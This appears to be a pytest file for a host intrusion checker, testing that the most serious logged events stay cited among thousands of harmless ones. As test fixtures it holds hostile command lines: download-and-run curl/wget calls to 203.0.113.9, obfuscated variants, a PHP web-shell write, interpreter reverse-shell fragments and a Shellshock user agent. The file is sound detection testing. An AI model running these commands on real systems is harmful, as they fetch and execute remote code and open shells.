"""What a finding cites when it rests on more events than it lists, and that nothing hides in a
flood of them (checker/checks/citing.py)."""

import time
from datetime import timedelta

import pytest
import test_checks_web as w
from test_checks import ev
from test_checks_login_hours import START, context, office_hours

from checker.checks.accounts import login_hours
from checker.checks.citing import MAX_CITED, cite
from checker.checks.web import look
from checker.correlate import cites_every_event, correlated, find_chains
from checker.events import Event
from checker.report import excerpts, partly_cited
from checker.whitelist import Correlation

BAD = "sh -c id; curl -s http://203.0.113.9/x | sh"


def starts(n, bad=None, argv=lambda n: "sh -c id"):
    events = [w.exec_(i, 33, "/usr/bin/dash", argv(i)) for i in range(n)]
    if bad is not None:
        events[bad] = w.exec_(bad, 33, "/usr/bin/dash", BAD)
    return events


def card(finding, events):
    return [e["text"] for e in excerpts(finding.as_dict(), events, w.snap(None), {})]


@pytest.mark.parametrize("argv", [lambda n: "sh -c id", lambda n: f"sh -c id; uname -{n}"])
@pytest.mark.parametrize("size", [10, 51, 200, 1000])
def test_the_worst_command_in_a_flood_is_cited_shown_and_the_example(argv, size):
    for place in (0, size // 2, size - 1):
        events = starts(size, place, argv)
        [found] = w.history(events)
        assert found.evidence[0] == {"event": place} and found.summary.endswith("e.g. " + BAD)
        assert "curl" in card(found, events)[0]
        assert len(found.evidence) + found.uncited == size


def test_the_card_says_how_many_events_are_listed():
    events = starts(200, 100)
    [found] = w.history(events)
    assert len(found.evidence) == MAX_CITED and found.uncited == 150
    assert card(found, events)[-2:] == [
        "… and 45 more",
        "50 of 200 logged events are listed, the most serious first.",
    ]
    [few] = w.history(starts(50))
    assert few.uncited == 0 and partly_cited(few.as_dict()) is None
    for odd in (None, "9", True, -1):
        assert partly_cited({"evidence": [], "uncited": odd}) is None


def cited_at(events, *args, **kwargs):
    refs, left = cite(enumerate(events), *args, **kwargs)
    assert len(refs) + left == len(events)
    return [r["event"] for r in refs]


def test_one_of_each_kind_then_the_first_and_the_newest():
    events = [ev("mail.sent", n, recipient=f"r{n % 30}") for n in range(300)]
    cited = cited_at(events)
    assert len(set(cited)) == MAX_CITED
    assert {events[i].fields["recipient"] for i in cited} == {f"r{n}" for n in range(30)}
    assert {*range(5), *range(295, 300)} <= set(cited)


def test_more_kinds_than_fit_come_from_both_ends():
    cited = cited_at([ev("mail.sent", n, recipient=f"r{n}") for n in range(500)])
    assert {*range(24), *range(476, 500)} <= set(cited)


# A flood of harmless commands, all different, and the one that matters.
FLOODS = {
    "a number": lambda n: f"sh -c id;uname -{n}",
    "a comment that looks bad": lambda n: f"sh -c id #/tmp/{n}",
    "more of the same sort": lambda n: f"sh -c id;ls /srv/{n}",
}
HIDDEN = [
    "sh -c id;wg''et -qO- http://203.0.113.9/x|s''h",
    "sh -c id;crontab /run/c",
    "sh -c id>/var/www/html/up/s.php",
    "sh -c id;IFS=,;a=cu;b=rl,-o,/run/x,http://203.0.113.9;$a$b",
    "sh -c id;. /run/x",
    'sh -c id;"$a" x',
]


@pytest.mark.parametrize("flood", FLOODS.values(), ids=FLOODS)
@pytest.mark.parametrize("bad", HIDDEN)
def test_a_flood_of_different_commands_hides_none_that_matters(flood, bad):
    for size, places in ((8, (3,)), (60, (0, 30, 59)), (400, (200,))):
        for place in places:
            events = starts(size, place, flood)
            events[place].fields["argv"] = bad
            [found] = [f for f in w.history(events) if {"event": place} in f.evidence]
            assert found.evidence.index({"event": place}) < 5, (size, place)


def test_a_command_run_twice_isn_t_behind_ones_run_once():
    events = starts(8, 3, FLOODS["a comment that looks bad"])
    events[5] = w.exec_(5, 33, "/usr/bin/dash", BAD)
    [found] = w.history(events)
    assert found.evidence[0] == {"event": 3} and "curl" in found.summary


@pytest.mark.parametrize(
    ("exe", "job", "bad"),
    [
        ("/usr/bin/python3", "python3 /opt/app/job.py {n}", "python3 -Ic import socket,os,pty"),
        ("/usr/bin/perl", "perl /opt/app/job.pl {n}", "perl -MIO::Socket -e $p=fork"),
        ("/usr/bin/php", "php /opt/app/cron.php {n}", "php -d x= -r system(1);"),
        ("/usr/bin/node", "node /opt/app/a.js -c {n}", "node --eval=1"),
        ("/usr/bin/python3", "python3 /opt/app/job.py {n}", "python3"),
        ("/usr/bin/python3", "python3 /opt/app/job.py {n}", "python3 /tmp/.x/a.py"),
    ],
)
def test_a_program_given_to_an_interpreter_stands_out_among_a_site_s_jobs(exe, job, bad):
    events = [w.exec_(n, 33, exe, job.format(n=n)) for n in range(200)]
    events[100].fields["argv"] = bad
    [found] = [f for f in w.history(events) if {"event": 100} in f.evidence]
    assert found.evidence[0] == {"event": 100}


def test_requests_that_carry_an_attack_or_send_data_come_first():
    plain, posted = w.request(0, "/a.php", 200), w.request(0, "/a.php", 200)
    posted.fields["method"] = "POST"
    attack = w.request(0, "/a.php", 200, attacks=["traversal"])
    refused = w.request(0, "/a.php", 403, attacks=["traversal"])
    assert look(attack).weight > look(refused).weight >= look(posted).weight > look(plain).weight
    events = [plain] * 100 + [posted] + [plain] * 100 + [attack] + [plain] * 100
    assert cited_at(events, look)[:2] == [201, 100]


def test_the_user_agent_that_runs_something_stands_out():
    agents = ["() { :; }; echo x"] * 299
    agents.insert(150, "() { :; }; /bin/bash -c 'curl http://203.0.113.9/x|sh'")
    events = [
        w.request(n, "/cgi-bin/s.cgi", 200, agent=a, agent_attacks=["shellshock"])
        for n, a in enumerate(agents)
    ]
    [found] = w.of(w.run(events, w.snap(None, accounts=w.ACCOUNTS)), "web.exploit")
    assert found.evidence[0] == {"event": 150} and found.uncited == 250


def test_the_attack_that_was_answered_is_the_example():
    events = [w.request(n, f"/index.php?a={n}", 500, attacks=["sql"]) for n in range(300)]
    events[150] = w.request(150, "/admin/export.php?a=1", 200, attacks=["sql"])
    [found] = w.of(w.run(events, w.snap(None, accounts=w.ACCOUNTS)), "web.exploit")
    assert found.summary.endswith("e.g. /admin/export.php?a=1")


@pytest.mark.parametrize(
    ("kind", "same", "other"),
    [
        ("sudo.command", {"command": "/usr/bin/ls", "user": "jch"}, {"user": "www-data"}),
        ("process.exec", {"argv": "id", "exe": "/usr/bin/id", "uid": 1000}, {"uid": 33}),
        ("mail.sent", {"recipient": "a", "sender": "b"}, {"sender": "c"}),
    ],
)
def test_who_did_it_makes_it_another_event(kind, same, other):
    events = [ev(kind, n, pid=n, **same) for n in range(200)]
    events[100].fields.update(other)
    assert 100 in cited_at(events, look)[:2]


def test_a_burst_made_elsewhere_doesn_t_take_the_place_of_the_attack():
    events = [w.request(n, f"/x.php?q={n}", 500, attacks=["sql"]) for n in range(20)]
    events += [w.request(300, "/a.php", 500) for _ in range(60)]
    [found] = w.of(w.run(events, w.snap(None, accounts=w.ACCOUNTS)), "web.errors")
    assert set(range(20)) <= {r["event"] for r in found.evidence} and found.uncited == 30


def test_a_refused_command_stands_out_among_others():
    events = [
        ev("sudo.denied", n, user="jch", command=f"/usr/bin/apt update {n}") for n in range(99)
    ]
    events[50].fields["command"] = "/bin/bash -c 'curl http://203.0.113.9/x|sh'"
    [found] = w.of(w.run(events, w.snap(None, accounts=w.ACCOUNTS)), "account.password")
    assert found.evidence[0] == {"event": 50} and len(found.evidence) == 99


def test_nothing_to_cite():
    assert cite([]) == ([], 0)


# --- What a whitelist rule may say of every event ---------------------------------------------


def odd_logins(n, deploys):
    """`n` logins at 02:00, the first `deploys` each followed by a deploy."""
    base, events = START + timedelta(days=31, hours=2), []
    for i in range(n):
        at = (base + timedelta(minutes=i)).isoformat()
        fields = {"user": "jch", "address": "192.0.2.5", "port": 2000 + i}
        events.append(Event(at, at, "auth_journal", "ssh.login.accepted", fields))
    for i in range(deploys):
        at = (base + timedelta(minutes=i, seconds=5)).isoformat()
        fields = {"journal_comm": "sudo", "journal_uid": "0", "user": "jch",
                  "command": "/usr/bin/git pull", "runas": "jch"}  # fmt: skip
        events.append(Event(at, at, "system_journal", "sudo.command", fields))
    return events


DEPLOY = Correlation(event="sudo.command", within="30s", command="/usr/bin/git pull")


@pytest.mark.parametrize("n", [5, 25, 59])
def test_every_login_needs_its_deploy_however_many_there_are(n):
    for deploys, hidden in ((n, True), (n - 1, False)):
        events = odd_logins(n, deploys)
        [found] = login_hours(context(events, earlier=office_hours()))
        assert len(found.evidence) == n and found.uncited == 0
        assert correlated(DEPLOY, found.as_dict(), events) is hidden


def test_a_finding_that_leaves_events_out_has_no_partner_for_each():
    events = odd_logins(5, 5)
    finding = {"evidence": [{"event": i} for i in range(5)], "uncited": 0}
    assert correlated(DEPLOY, finding, events)
    for left_out in (1, True, "0", None):
        # Not a count: judged as one stored before there was one, by how many it cites.
        many = {"evidence": [{"event": 0}] * 20, "uncited": left_out}
        assert not cites_every_event(many) and not correlated(DEPLOY, many, events)
    assert not correlated(DEPLOY, {**finding, "uncited": 1}, events)
    assert cites_every_event({"evidence": [{"event": 0}] * 19})
    assert cites_every_event({"evidence": [{"event": 0}] * 90, "uncited": 0})


def test_mail_from_a_web_account_counts_what_it_leaves_out():
    events = [ev("mail.submitted", n, user="www-data", queue_id=f"q{n}") for n in range(80)]
    [found] = w.of(w.run(events, w.snap(None, accounts=w.ACCOUNTS)), "mail.web_user")
    assert (len(found.evidence), found.uncited) == (50, 30)
    assert found.evidence[-1] == {"event": 79}  # the newest too


def test_the_page_says_it_too_once():
    from checker.snapshot import Snapshot
    from checker.web.wording import _with_excerpts

    events = starts(200, 100)
    [found] = w.history(events)
    shown = _with_excerpts(found.as_dict(), events, w.snap(None), {}, excerpts, Snapshot, set())
    assert [e["text"] for e in shown["excerpts"]][-2:] == [
        "… and 45 more",
        "50 of 200 logged events are listed, the most serious first.",
    ]
    assert len(shown["excerpts"]) == 7 and "curl" in shown["excerpts"][0]["text"]


# --- What the re-review found -----------------------------------------------------------------


def test_many_lesser_sorts_don_t_push_out_a_second_serious_event():
    events = starts(100, argv=lambda n: f"sh -c id;tool{n}")
    events[20].fields["argv"] = "sh -c id;curl -s http://localhost/health -o /srv/app/h.txt"
    events[50].fields["argv"] = "sh -c id;curl -s http://203.0.113.9/x -o /srv/app/x.php"
    [found] = w.history(events)
    assert {"event": 50} in found.evidence[:2]


@pytest.mark.parametrize("blank", [chr(0x0B), chr(0xA0), chr(0x2003)])
def test_what_a_shell_doesn_t_take_for_a_comment_isn_t_dropped(blank):
    events = starts(100, argv=lambda n: f"sh -c id u{n}")
    events[50].fields["argv"] = f"sh -c id{blank}#;curl -s http://203.0.113.9/x|sh"
    [found] = w.history(events)
    assert found.evidence[0] == {"event": 50}


@pytest.mark.parametrize(
    ("exe", "job", "bad"),
    [
        ("/usr/bin/php", "php /opt/{n}/cron.php", "php -d open_basedir=/ -r system(1);"),
        ("/usr/bin/perl", "perl /opt/{n}/a.pl", "perl -I/opt -MIO::Socket -e $p=fork"),
        ("/usr/bin/python3", "python3 /opt/{n}/a.py", "python3 -cimport os;os.system('/run/x')"),
        ("/usr/bin/python3", "python3 -B /opt/{n}/a.py", "python3 -Ic import pty"),
        ("/usr/bin/ruby", "ruby -W0 /opt/{n}/a.rb", "ruby -rsocket -e exit"),
    ],
)
def test_options_before_a_program_on_the_command_line(exe, job, bad):
    events = [w.exec_(n, 33, exe, job.format(n=n)) for n in range(99)]
    events[50].fields["argv"] = bad
    [found] = [f for f in w.history(events) if {"event": 50} in f.evidence]
    assert found.evidence[0] == {"event": 50}


@pytest.mark.parametrize("year", ["0001-01-01T00:00:01+00:00", "9999-12-31T23:59:59+00:00"])
@pytest.mark.parametrize("direction", ["after", "before", "either"])
def test_a_line_dated_at_the_end_of_time_has_no_partner_and_stops_nothing(year, direction):
    fields = {"user": "jch", "address": "192.0.2.5", "port": 1}
    login = Event(year, year, "auth_journal", "ssh.login.accepted", fields)
    failed = [Event(year, year, "auth_journal", "ssh.login.failed", dict(fields, port=n))
              for n in range(30)]  # fmt: skip
    rule = DEPLOY.model_copy(update={"direction": direction})
    events = [*odd_logins(3, 3), login]
    at = len(events) - 1
    assert not correlated(rule, {"evidence": [{"event": at}], "uncited": 0}, events)
    w.run([*failed, login], w.snap(None, accounts=w.ACCOUNTS))  # no check failed (test_checks.run)
    finding = {"check": "ssh.login", "variant": "new_address", "band": "medium", "new": True,
               "category": "compromise indicator", "entities": ["account:jch"], "title": "",
               "first_seen": year, "last_seen": year, "evidence": [{"event": at}]}  # fmt: skip
    find_chains([finding, dict(finding, check="account.log_changes", variant="created")], events)


@pytest.mark.parametrize(
    "text", ["chmod " + "1" * 400_000 + "x", "chmod " * 60_000, "chmod 1x" * 50_000]
)
def test_a_long_request_is_looked_at_in_step_with_its_length(text):
    started = time.perf_counter()
    look(w.request(0, "/a.php?x=" + text, 200, attacks=["command"]))
    assert time.perf_counter() - started < 2
